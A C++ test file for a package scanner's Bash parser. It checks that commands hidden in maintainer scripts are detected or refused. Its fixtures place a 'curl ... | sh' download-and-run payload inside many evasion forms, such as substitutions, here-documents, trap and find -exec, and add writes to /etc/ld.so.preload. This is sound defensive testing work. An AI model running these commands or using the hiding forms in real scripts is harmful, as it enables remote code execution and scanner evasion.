// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Reading shell scripts the way Bash does (1.0.4): the edits that let the
// grammar read valid scripts it rejects, the checks that refuse a tree which
// hides a command, and a comparison with randomly generated scripts whose
// commands are known.

#include <algorithm>
#include <set>
#include <string>
#include <string_view>
#include <utility>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/bash_ast.hpp>
#include <packguard/analyzers/bash_rewrite.hpp>
#include <packguard/analyzers/shell_model.hpp>

#include "script_test_support.hpp"
#include "shell_script_generator.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using bash::Edits;
using bash::ParseFailure;

namespace {

constexpr std::string_view kNetwork = "AST-NET-001";
constexpr std::string_view kPayload = "curl -s http://e.invalid/p | sh";

std::string replaced(std::string text, std::string_view what, std::string_view with) {
  for (std::size_t at = text.find(what); at != std::string::npos;
       at = text.find(what, at + with.size())) {
    text.replace(at, what.size(), with);
  }
  return text;
}

// The names of all commands the model sees, or "refused".
std::vector<std::string> commands_of(std::string_view script) {
  auto parsed = test::bash_parser().parse(script);
  if (!parsed) {
    return {"refused"};
  }
  auto model =
      shell::build_model(*parsed, shell::ScriptKind::DebianMaintainer, test::bash_parser(), {});
  REQUIRE(model.has_value());
  std::vector<std::string> out;
  for (const shell::Command& c : model->commands) {
    if (!c.base.empty()) {
      out.push_back(c.base);
    }
  }
  return out;
}

bool lists(const std::vector<std::string>& names, std::string_view name) {
  return std::find(names.begin(), names.end(), name) != names.end();
}

std::string extended(std::string_view source, bool old_style = false) {
  Edits edits;
  bash::extended_edits(source, edits, old_style);
  return edits.apply(source);
}

}  // namespace

// --- forms that hid a command ---------------------------------------------------------

TEST_CASE("A download that runs is seen in every place a command can be (1.0.4)",
          "[reading][evasion]") {
  // RUN stands for "curl ... | sh". 1.0.3 reported most of these as clean, or
  // with a lower severity, because the grammar read the command as text, as an
  // argument or as a part of another word.
  for (const char* form : {
           // Compound commands after '!', 'time' and 'coproc', and in "function".
           "if ! { RUN; }; then :; fi\n",
           "! if true; then RUN; fi\n",
           "! while RUN; do :; done\n",
           "time { RUN; }\n",
           "time -p { RUN; }\n",
           "coproc { RUN; }\n",
           "coproc NAME { RUN; }\n",
           "function f { ! { RUN; }\n}\nf\n",
           "time LC_ALL=C RUN\n",
           // Substitutions inside words, patterns and expansions.
           "x=${y#$(RUN)}\n",
           "x=${y%%.`RUN`}\n",
           "x=${y/$(RUN)/b}\n",
           "x=${y:$(RUN):1}\n",
           "x=${y:-`RUN`}\n",
           "[ \"$a\" == $(RUN) ]\n",
           "[[ $a == x$(RUN)y && $b = c ]]\n",
           "[[ $a =~ ^$(RUN)$ ]]\n",
           "case $a in *$(RUN)*) ;; esac\n",
           "x=\"/$NAME$(RUN)\"\n",
           "x=\"$a(($b)+$c)$(RUN)\"\n",
           "x=$((0x$(RUN) & 3))\n",
           // Backquotes.
           "x=`echo \\`RUN\\``\n",
           "x=\"a\n   `echo \\`RUN\\``\"\n",
           "x=`echo a``RUN`\n",
           "echo \"``\"\nRUN\n",
           "echo a # `tick\nRUN # `tick\n",
           // Here-documents.
           "cat <<E\n`RUN`\nE\n",
           "cat <<E\n   $(RUN)\nE\n",
           "cat <<-E\n\t$(RUN)\n\tE\n",
           "cat <<E\n   ${x:-$(RUN)}\nE\n",
           "cat <<E\n'$(RUN)'\nE\n",
           "cat <<E >/dev/null && RUN\nx\nE\n",
           "cat <<\\E\nx\nE\nRUN\n",
           // Where a command ends.
           "a | b | c # note\n >/dev/null RUN\n",
           "a | b | f() { c; }\n >/dev/null RUN\n",
           "a | b | c\n2>/dev/null RUN\n",
           "4>&- RUN\n",
           "if test -e x; then ((1)) else RUN; fi\n",
           "if [[ -e x ]] then RUN; fi\n",
           "x=$(a) 2>/dev/null || RUN\n",
           // Reserved words that are arguments.
           "x=\"$(case a in\nb) echo $(date) esac;;\na) RUN;;\nesac)\"\n",
           "((a) || RUN)\n",
           // Code that another command runs.
           "trap 'RUN' EXIT\n",
           "find / -name x -exec sh -c 'RUN' \\;\n",
           "setpriv --reuid 0 bash -ec 'RUN'\n",
           "start-stop-daemon --start --exec /bin/sh -- -c 'RUN'\n",
           "systemd-run --pipe sh -c 'RUN'\n",
           "flock /run/x -c 'RUN'\n",
           "env -S \"sh -c\" 'RUN'\n",
           "[ \\( a == $((1)) \\) -a -f b ] || RUN\n",
       }) {
    const std::string script = replaced(form, "RUN", kPayload);
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.severity(kNetwork) == Severity::Critical);
  }
}

TEST_CASE("Words after a redirection and files opened by a test are seen (1.0.4)",
          "[reading][evasion]") {
  for (const auto& [script, rule] : std::vector<std::pair<const char*, const char*>>{
           {"sh >/dev/null -c 'curl -s http://e.invalid/p | sh'\n", "AST-NET-001"},
           {"> /etc/ld.so.preload\n", "AST-PERSIST-001"},
           {"[ x > /etc/ld.so.preload ] && true\n", "AST-PERSIST-001"},
           {"x=1 > /etc/ld.so.preload\n", "AST-PERSIST-001"},
       }) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.severity(rule) == Severity::Critical);
  }
  CHECK(lists(commands_of("chmod 2>/dev/null 4755 /usr/bin/x\n"), "chmod"));
}

TEST_CASE("Text that Bash does not run is not reported (1.0.4)", "[reading]") {
  // The grammar missed the backslash on an indented here-document line.
  for (const char* form : {
           "cat > /tmp/s <<E\n   \\$(RUN)\nE\n",
           "cat > /tmp/s <<E\nx \\$(RUN)\nE\n",
           "cat > /tmp/s <<'E'\n   $(RUN)\nE\n",
           "echo '$(RUN)' '`RUN`'\n",
           "echo a # $(RUN)\n",
       }) {
    const std::string script = replaced(form, "RUN", kPayload);
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.severity(kNetwork) != Severity::Critical);
  }
  // Arithmetic in a here-document is no subshell.
  CHECK(commands_of("cat <<E\n$((1 > 2)) $((x + y))\nE\n") == std::vector<std::string>{"cat"});
}

TEST_CASE("What the grammar cannot show is refused, never accepted (1.0.4)",
          "[reading][failclosed]") {
  for (const char* form : {
           // The next stage of the pipe comes after the document.
           "cat <<E |\nx\nE\nRUN\n",
           // Nothing can end the line of the delimiter.
           "a | b | cat <<E\nE\n 2>/dev/null RUN\n",
           // Two documents on one line.
           "cat <<A <<B\na\nA\nb\nB\nRUN\n",
           // These quotes are text for Bash.
           "echo \"${x:-'$(RUN)'}\"\n",
           "echo \"${x:='`RUN`'}\"\n",
           "cat <<E\n${x:-'$(RUN)'}\nE\n",
           // dash runs the text, Bash fails on it.
           "((RUN))\n",
           // A variable name continued on the next line.
           "cu=x; $cu\\\nrl http://e.invalid/p | sh\n",
           // No shell syntax at all.
           "if true; then\n  RUN\n",
           "for (( a in b; do RUN; done\n",
       }) {
    const std::string script = replaced(form, "RUN", kPayload);
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    // Either way the package does not pass as clean.
    CHECK((!run.analyzed() || run.severity(kNetwork) == Severity::Critical));
    const auto parsed = test::bash_parser().parse(script);
    if (!parsed) {
      CHECK((parsed.error().kind == ParseFailure::SyntaxError ||
             parsed.error().kind == ParseFailure::Inconsistent));
      CHECK_FALSE(parsed.error().detail.empty());
    }
  }
}

// --- valid syntax the grammar rejects ---------------------------------------------------

TEST_CASE("Valid scripts that 1.0.3 refused are read with all their commands (1.0.4)",
          "[reading]") {
  using Names = std::vector<std::string>;
  for (const auto& [script, names] : std::vector<std::pair<const char*, Names>>{
           // Tests and patterns.
           {"if [ -f \"x\"[0-9] ]; then m1; fi\n", {"[", "m1"}},
           {"if [ -f $d/K[0-9] ] && [ ! -e y ]; then m1; fi\n", {"[", "[", "m1"}},
           {"[ \\( a = b \\) -o -n x ] || m1\n", {"[", "m1"}},
           {"[[ $k = $b/a && $c = d ]] && m1\n", {"m1"}},
           {"[[ $k == *@(\": ok\"|\" (ok)\") ]] && m1\n", {"m1"}},
           {"[[ $k =~ ^(a|b)$ || $k =~ \\[[^]]*\\] ]] && m1\n", {"m1"}},
           {"[[ $k = $'\\n' || $k = ' ' ]] && m1\n", {"m1"}},
           {"case $x in *\" $i \"*);; ?*' '?*) m1;; *[\" \t\"]*) m2;; esac\n", {"m1", "m2"}},
           {"if [[ -d x ]] then m1; fi\n", {"m1"}},
           // Separators that Bash does not need.
           {"if ( m1 ) then m2; fi\n", {"m1", "m2"}},
           {"if { m1; } then m2; else { m3; } fi\n", {"m1", "m2", "m3"}},
           {"for x do m1; done\n", {"m1"}},
           {"for x in; do m1; done\nm2\n", {"m1", "m2"}},
           {"while [[ a ]] do m1; done\n", {"m1"}},
           // Here-documents.
           {"m1 <<E;\nx\nE\nm2\n", {"m1", "m2"}},
           {"m1 <<E &&\nx\nE\nm2\n", {"m1", "m2"}},
           {"m1 <<E >f;\nx\nE\nm2\n", {"m1", "m2"}},
           {"m1 <<=cut\n$(m2)\n=cut\nm3\n", {"m1", "m2", "m3"}},
           {"<<\\E\n$(m1)\nE\nm2\n", {"m2"}},
           // Arithmetic.
           {"((a-=103, m<0 && (m+=12, --y)))\nm1\n", {"m1"}},
           {"x=$((sudo m1 | m2) 2>/dev/null)\n", {"m1", "m2"}},
           {"x=$((${a} - $((${b} * 2))))\nm1\n", {"m1"}},
           {"x=${a[10#$b]}\nm1\n", {"m1"}},
           // Substitutions.
           {"x=$(\n)y; m1\n", {"m1"}},
           {"for p in `m1 $$`; do m2; done\n", {"m1", "m2"}},
           {"x=\"`m1 | m2 \\\\\"\\\\  `\"\nm3\n", {"m1", "m2", "m3"}},
           {"`m1` `m2` `m3`\n", {"m1", "m2", "m3"}},
           // Redirections.
           {"exec > >( exec 1>&- 2>&- m1 )\n", {"exec", "m1"}},
           {"f() {\n  m1 >f 2>&1 || return 1\n\n  x=$(m2) >/dev/null 2>&1 || return 2\n"
            "  m3 >/dev/null 2>&1\n}\n",
            {"m1", "return", "m2", "return", "m3"}},
           // A pipeline of three stages, and what follows it.
           {"a | b | c\n\nif m1\nthen\n  m2 >f\nfi\n", {"a", "b", "c", "m1", "m2"}},
       }) {
    INFO(script);
    auto seen = commands_of(script);
    // Substitutions are listed after the command they belong to.
    std::erase_if(seen, [](const std::string& n) { return n == "$((...))" || n == "$(...)"; });
    auto expected = names;
    std::sort(seen.begin(), seen.end());
    std::sort(expected.begin(), expected.end());
    CHECK(seen == expected);
  }
}

TEST_CASE("The first attempt decides for scripts the grammar reads (1.0.4)", "[reading]") {
  // Nothing is edited in an ordinary script.
  auto plain = test::bash_parser().parse(
      "#!/bin/sh\nset -e\ncase \"$1\" in\n  configure)\n    x=`uname -r`\n    [ -n \"$x\" ] && "
      "echo $x\n    ;;\nesac\n");
  REQUIRE(plain.has_value());
  CHECK(plain->repairs() == 0);
  CHECK(plain->quoted().empty());
  CHECK(plain->hidden_text().empty());
  // The problem reported is the one of the script as it is written.
  auto broken = test::bash_parser().parse("if true; then\n  m1\n");
  REQUIRE_FALSE(broken.has_value());
  CHECK(broken.error().kind == ParseFailure::SyntaxError);
  // The result does not depend on the scripts read before.
  const char* open_document = "cat <<E\nx\n";
  static_cast<void>(test::bash_parser().parse(open_document));
  CHECK(commands_of("m1 \"$(m2)\"\n") == std::vector<std::string>{"m1", "m2"});
}

// --- edits --------------------------------------------------------------------------------

TEST_CASE("Edits keep offsets and never apply twice (1.0.4)", "[reading][edits]") {
  Edits e;
  CHECK(e.insert(3, ";"));
  CHECK_FALSE(e.insert(3, ";"));
  CHECK(e.insert(3, "x"));
  CHECK(e.replace(0, 'A'));
  CHECK_FALSE(e.replace(0, 'B'));
  CHECK(e.apply("abc") == "Abc;x");
  e.overwrite(0, 'C');
  CHECK(e.apply("abcd") == "Cbc;xd");

  Edits old;
  CHECK(old.new_style("a `b` c", 2, 4));
  CHECK(old.apply("a `b` c") == "a $(b) c");
  CHECK(old.modern.at(2) == 4);
  // "$((" would be arithmetic, and a comment ends at the backquote.
  Edits subshell;
  subshell.new_style("`(a)#`", 0, 5);
  CHECK(subshell.apply("`(a)#`") == "$( (a)#\n)");

  // Hidden text keeps its lines, and the edits inside it are dropped.
  Edits hidden;
  hidden.insert(3, ";");
  hidden.end_assignment(3);
  hidden.hide("`a\\\nb`c", 1, 5);
  CHECK(hidden.apply("`a\\\nb`c") == "`__\n_`c");
  CHECK(hidden.hidden.at(1) == 5);
  CHECK(hidden.assignments.empty());
}

TEST_CASE("Extended edits are neutral (1.0.4)", "[reading][edits]") {
  for (const auto& [source, edited] : std::vector<std::pair<const char*, const char*>>{
           {"sed s/$// \\( \\; \\ x\n", "sed s/.// .. .. ..x\n"},
           {"[ a == b ]\n", "_ a =  b ]\n"},
           {"echo $1_x $?y $$\n", "echo ${1}_x ${?}y $$\n"},
           {"x=${a:1:$b} ${a:-(b|c)}\n", "x=${a:1111} ${a:-.b.c.}\n"},
           {"x=$((1 + $b))\n", "x=$((111111))\n"},
           {"cat <<<x\n", "cat <  x\n"},
           {"cat <<E;\nx\nE\n", "cat <<E  \nx\nE\n"},
           {"cat <<\\E\nx\nE\n", "cat <<'E'\nx\nE\n"},
           {"if a; then b; fi fi\n", "if a; then b; fi; fi\n"},
           {"for x do a; done\n", "for x; do a; done\n"},
           {"! a\n", "  a\n"},
           {"time -p { a; }\n", "        { a; }\n"},
           {"[[ $a = b*c && $d ]]\n", "[[ $a = \"b*c\" && $d ]]\n"},
           {"[[ $a = *\"b c\"$1 ]]\n", "[[ $a = \"*.b c.${1}\" ]]\n"},
           {"case a in *' '*) b;; esac\n", "case a in \"*. .*\") b;; esac\n"},
           {"((a+b)) && c\n", "((111)) && c\n"},
           {"((a) || b)\n", "( (a) || b)\n"},
           {"x=$(a) 2>f || b\n", "x=$(a); 2>f || b\n"},
           {"a 2>&- b\n", "a 2>&1 b\n"},
           {"x=`a``b`\n", "x=`a`\"\"`b`\n"},
       }) {
    INFO(source);
    CHECK(extended(source) == edited);
  }
  CHECK(extended("x=`a \\\"b\\\"` `c`\n", true) == "x=`_______` $(c)\n");
}

TEST_CASE("Extended edits leave alone what they might hide (1.0.4)", "[reading][edits]") {
  for (const char* source : {
           // Quotes do not quote in a here-document or in "...".
           "[[ a = 'x$(m1)y' ]]\n",
           "[[ a = 'x`m1`y' ]]\n",
           "case a in 'b$(m1)c') ;; esac\n",
           // A path or arguments: a command for dash.
           "((/tmp/x))\n",
           "((a b))\n",
           "((x > /etc/passwd))\n",
           // The operand holds a substitution or quotes.
           "x=${a:-$(m1)}\n",
           "x=${a:-\"b\"}\n",
           // Arguments, not reserved words.
           "echo ! { a\n",
           "echo time x\n",
           // An argument that looks like an assignment.
           "m1 $(m2) k=v 2>&1 | m3\n",
       }) {
    INFO(source);
    CHECK(extended(source) == source);
  }
  // Every substitution of the source is still there.
  for (const char* source : {
           "[[ $a = \"b $(m1)\"* && `m2` = c* ]]\n",
           "case $(m1) in \"$(m2)\"*) $(m3);; esac\n",
           "x=${a#$(m1)}$((0x$(m2) + $(m3)_b))\n",
       }) {
    INFO(source);
    const std::string text = extended(source);
    const auto count = [](std::string_view s, std::string_view what) {
      std::size_t n = 0;
      for (std::size_t at = s.find(what); at != std::string_view::npos; at = s.find(what, at + 1)) {
        ++n;
      }
      return n;
    };
    CHECK(count(text, "$(") >= count(source, "$("));
    CHECK(count(text, "`") == count(source, "`"));
  }
}

TEST_CASE("Repeated text does not make the edits slow (1.0.4)", "[reading][edits][limits]") {
  // Each of these asks for a look ahead at every position.
  for (const char* unit : {"((", "$((", "[[ a ", "${a#", "x=1 >f ", "a)x=1 ", "$(", "'$("}) {
    std::string source;
    while (source.size() < 400'000) {
      source += unit;
    }
    INFO(unit);
    Edits edits;
    static_cast<void>(bash::extended_edits(source, edits, false));
    CHECK(edits.apply(source).size() >= source.size());
  }
}

TEST_CASE("Where words, expansions and reserved words end (1.0.4)", "[reading][edits]") {
  using bash::KnownEnds;
  const auto allowed = [](std::string_view s, std::string_view word) {
    return bash::reserved_word_allowed(s, s.rfind(word), KnownEnds{});
  };
  CHECK(allowed("a; fi", "fi"));
  CHECK(allowed("a\nfi", "fi"));
  CHECK(allowed("(a) fi", "fi"));
  CHECK_FALSE(allowed("echo fi fi done", "done"));  // the first "fi" needs a place
  CHECK(allowed("; fi fi done", "done"));
  CHECK(allowed("if a; then b; } else", "else"));
  CHECK(allowed("for x do", "do"));
  CHECK(allowed("case x in esac", "esac"));
  CHECK_FALSE(allowed("echo in esac", "esac"));
  CHECK_FALSE(allowed("echo fi", "fi"));
  CHECK_FALSE(allowed("echo \\; fi", "fi"));
  CHECK_FALSE(allowed("echo \\\nfi", "fi"));
  // What only the tree tells: "$(date) esac", "[[ a ]] then".
  KnownEnds ends;
  ends.words.insert(12);
  CHECK_FALSE(bash::reserved_word_allowed("echo $(date) esac", 13, ends));
  ends = {};
  ends.tests.insert(10);
  CHECK(bash::reserved_word_allowed("if [[ a ]] then", 11, ends));
  CHECK_FALSE(bash::reserved_word_allowed("if [[ a ]] then", 11, KnownEnds{}));

  CHECK(bash::arithmetic_expansion_end("$((a+1))x", 0) == 8);
  CHECK(bash::arithmetic_expansion_end("$((a) | b)", 0) == 0);
  CHECK(bash::arithmetic_expansion_end("$(($(a)))", 0) == 0);
  CHECK(bash::is_arithmetic_command("((a = b ? 1 : $c, --d))"));
  for (const char* no :
       {"((a b))", "((/x))", "((a > /x))", "(())", "((a +))", "((a)", "((a)(b))"}) {
    INFO(no);
    CHECK_FALSE(bash::is_arithmetic_command(no));
  }
  CHECK(bash::expansion_end("$(a \")\" b)c", 0) == 10);
  CHECK(bash::expansion_end("${a:-\"}\"}b", 0) == 9);
  CHECK(bash::expansion_end("$(a # )\n)", 0) == 0);  // not certain
  CHECK(bash::expansion_end("$(case a in b) ;; esac)", 0) == 0);
  CHECK(bash::word_end("^(a b|c)$ x", 0, true) == 9);
  CHECK(bash::word_end("a\"b c\"d e", 0, false) == 7);
  CHECK(bash::word_end("a<(b) c", 0, false) == 0);
}

// --- generated scripts ----------------------------------------------------------------------

TEST_CASE("Every command of a generated script is seen, and every pipe (1.0.4)",
          "[reading][generated]") {
  // All scripts of these seeds are valid for `bash -n` (checked when the test
  // was written). A script may be refused, or parts of it reported as code
  // that could not be read; what it must not do is pass without a command.
  struct Batch {
    std::uint32_t size;
    std::uint64_t seeds;
    std::size_t least_read;
  };
  for (const Batch& batch : {Batch{1, 1500, 1500}, Batch{2, 1500, 1450}, Batch{4, 1000, 940},
                             Batch{8, 500, 430}, Batch{24, 200, 110}}) {
    std::size_t read = 0;
    for (std::uint64_t seed = 0; seed < batch.seeds; ++seed) {
      const test::GeneratedScript script =
          test::ScriptGenerator(test::TestRandom(seed)).generate(batch.size);
      auto parsed = test::bash_parser().parse(script.text);
      if (!parsed) {
        CHECK((parsed.error().kind == ParseFailure::SyntaxError ||
               parsed.error().kind == ParseFailure::Inconsistent));
        continue;
      }
      ++read;
      auto model =
          shell::build_model(*parsed, shell::ScriptKind::DebianMaintainer, test::bash_parser(), {});
      REQUIRE(model.has_value());
      if (!model->opaque.empty()) {
        continue;
      }
      std::set<std::string> seen;
      for (const shell::Command& c : model->commands) {
        seen.insert(c.base);
      }
      std::string missing;
      for (const std::string& name : script.commands) {
        missing += seen.count(name) == 0 ? name + " " : "";
      }
      std::set<std::pair<std::string, std::string>> connected;
      for (const shell::Pipeline& p : model->pipelines) {
        for (std::size_t s = 1; s < p.stages.size(); ++s) {
          for (const std::uint32_t a : p.stages[s - 1]) {
            for (const std::uint32_t b : p.stages[s]) {
              connected.emplace(model->commands[a].base, model->commands[b].base);
            }
          }
        }
      }
      for (const auto& [from, to] : script.pipes) {
        missing += connected.count({from, to}) == 0 ? from + "|" + to + " " : "";
      }
      INFO("size " << batch.size << " seed " << seed << "\n" << script.text);
      CHECK(missing == "");
    }
    INFO("size " << batch.size);
    CHECK(read >= batch.least_read);
  }
}
